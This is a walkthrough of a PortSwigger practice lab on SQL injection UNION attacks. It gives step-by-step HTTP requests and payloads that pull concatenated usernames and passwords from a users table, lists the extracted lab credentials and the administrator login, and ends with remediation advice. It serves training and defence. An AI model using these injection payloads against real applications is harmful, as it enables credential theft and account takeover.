# Lab: SQL injection UNION attack, retrieving multiple values in a single column
- **Lab Link:** [PortSwigger Academy](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-retrieving-multiple-values-within-a-single-column/sql-injection/union-attacks/lab-retrieve-multiple-values-in-single-column)
- **Level:** Practitioner
- **Vulnerability:** SQL Injection (In-band / UNION Attack)
- **CWE:** [CWE-89: SQL Injection](https://cwe.mitre.org/data/definitions/89.html)
- **OWASP:** A03:2021 – Injection


---

## Lab Description
The application contains an SQL injection vulnerability in its product category filter. When a user selects a category, the backend executes an SQL query to retrieve items without validating input or using Parameterized Queries. The objective is to perform an SQL injection UNION attack to retrieve multiple values (`username` and `password` columns) from the table called `users` in a single column.

---

## 1. Analysis
- **Vulnerable Parameter:** `category` (GET `/filter?category=...`)
- **Predicted Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'Gifts' ...;
  ```
- **Detection:**
  - Sending a single quote (`'`) breaks the query syntax and triggers an HTTP `500 Internal Server Error`.
  - Appending a comment sequence (`'-- -`) neutralizes the remainder of the query and returns an HTTP `200 OK`, confirming that the input is concatenated directly into the SQL query without proper sanitization.

---

## 2. Exploitation

### Step 1: Breaking the query structure
- **Request:**
  ```http
  GET /filter?category=C' HTTP/2
  ```
- **Result:** The server returns `500 Internal Server Error`, confirming an unhandled SQL syntax error caused by the unbalanced single quote.

![Step 1](images/step1.png)

### Step 2: Neutralizing the query with SQL comments
- **Request:**
  ```http
  GET /filter?category=C'--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK`. The comment characters successfully discarded the rest of the original query, confirming we have control over the SQL execution flow.

![Step 2](images/step2.png)

### Step 3: Injecting ORDER BY payloads to determine the number of columns
- **Payload:** `C'+ORDER+BY+1--+-` (incrementing 1, 2, 3, ...)
- **Injected Backend Query:**
  ```sql
  SELECT * FROM products WHERE category = 'C' ORDER BY 1 -- ' ...;
  ```
- **Request:**
  ```http
  GET /filter?category=C'+ORDER+BY+1--+- HTTP/2
  ```
- **Result:** The `ORDER BY` clause sorts results by the specified column index. Testing incrementally, payloads with `ORDER BY 1` and `ORDER BY 2` both returned `200 OK`. However, `ORDER BY 3` returned `500 Internal Server Error` (out of range). This confirms that the original query returns exactly **2 columns**.

![Step 3](images/step3.png)

### Step 4: Determining which column can contain string data
Since Step 3 confirmed that the original query returns 2 columns, we test each column with the string `'A'` (using a `NULL` value in the remaining column) to determine which column can be used to retrieve usernames and passwords.
- **Payload:** `C'+UNION+SELECT+'A',NULL--+-` and `C'+UNION+SELECT+NULL,'A'--+-`
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+'A',NULL--+- HTTP/2
  GET /filter?category=C'+UNION+SELECT+NULL,'A'--+- HTTP/2
  ```
- **Result:** Only the second payload causes the server to return `200 OK` (the first payload returns `500 Internal Server Error`). This indicates that we must use the second column to retrieve both `username` and `password` from the `users` table.

![Step 4](images/step4.png)

### Step 5: Retrieving usernames and passwords from the users table in a single column (Final Payload)
Step 4 confirmed that we can only use the second column to retrieve both `username` and `password`, so we must concatenate both values into a single string. We use the `||` operator to concatenate multiple values (note that string concatenation syntax varies across different SQL dialects).
- **Payload:** `C'+UNION+SELECT+NULL,username+||+'-'+||+password+FROM+users--+-` 
(The '-' character is used as a delimiter to separate `username` and `password`, any other delimiter character can be used instead)
- **Request:**
  ```http
  GET /filter?category=C'+UNION+SELECT+NULL, username+||+'-'+||+password+FROM+users--+- HTTP/2
  ```
- **Result:** The server responds with `200 OK` and returns 3 accounts along with their associated passwords.
- **Extracted Credentials:**
  - `carlos` : `ijk3htgtvxe2ml09xrkx`
  - `administrator` : `hjwsjmmjprahjzbrdmhr`
  - `wiener` : `rgy3azjho2rcym82l6zz`

![Step 5](images/step5.png)

### Step 6: Logging in as the administrator
Navigate to `/login` and submit the credentials retrieved in Step 5 (`administrator` / `hjwsjmmjprahjzbrdmhr`).
- **Result:** Successfully authenticated as the `administrator` user, and the lab is solved.

![Step 6](images/step6.png)
---

## 3. Impact
- **Administrative Account Takeover:** An attacker can retrieve plaintext or hashed credentials directly from the database and log into administrative accounts, gaining full control over the application.
- **Sensitive Data Exposure:** Internal database records (including usernames and passwords) are exposed to unauthorized users through an unauthenticated endpoint.

---

## 4. Remediation
- **Parameterized Queries (Prepared Statements):** Use parameterized queries instead of string concatenation to ensure user input is always treated strictly as literal data, never as executable SQL commands.
- **Input Validation:** Enforce an allow-list on the `category` parameter to accept only valid, pre-defined values before processing the query.
